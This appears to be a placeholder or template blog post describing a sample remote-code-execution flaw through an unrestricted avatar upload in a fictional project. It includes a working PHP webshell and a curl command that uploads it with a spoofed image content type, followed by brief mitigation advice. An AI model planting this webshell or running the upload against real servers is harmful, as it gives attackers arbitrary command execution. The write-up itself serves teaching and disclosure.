---
title: "Sample Title"
date: "2025-07-25T00:18:00+07:00"
version: "1.0.0"
---

This is the full article about a sample RCE in FakeProject. In this post, we'll dive deep into the technical details of the vulnerability, from initial discovery to final exploitation. The vulnerability exists in the file upload functionality of the user profile page.

![Diagram of the vulnerability](https://placehold.co/800x400/1f2937/3b82f6?text=Vulnerability+Diagram)

![Sample Image](/blogs/views/sample1/assets/image.png)

### The Vulnerability: Unrestricted File Upload
The core of the issue lies in the `upload_avatar.php` script. The script checks the `Content-Type` header but fails to validate the file extension or its actual content. This allows an authenticated user to upload a PHP webshell disguised as an image.

### Proof of Concept (PoC)
To exploit this, we can use `curl` to upload a simple webshell. First, create a file named `shell.php`:

```php
<?php
// A simple webshell
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
    die;
}
?>
```

Then, use the following `curl` command to upload it, pretending it's a PNG image:

```bash
# Upload the file with a fake content type
curl -X POST -H "Content-Type: image/png" \
-F "file=@shell.php" \
-b "session=YOUR_SESSION_COOKIE" \
[http://target.com/upload_avatar.php](http://target.com/upload_avatar.php)
```

> This is a classic example of why client-side validation is never enough. Always validate and sanitize user-supplied data on the server.

### Impact and Mitigation
Once the webshell is uploaded, an attacker can execute arbitrary commands on the server, leading to a full system compromise. To fix this, the developers should implement strict server-side validation on all file uploads. More details can be found on the [official patch notes](#).

### References
* [http://sth.com](http://sth.com)
* [http://sth.com](http://sth.com)
* [http://sth.com](http://sth.com)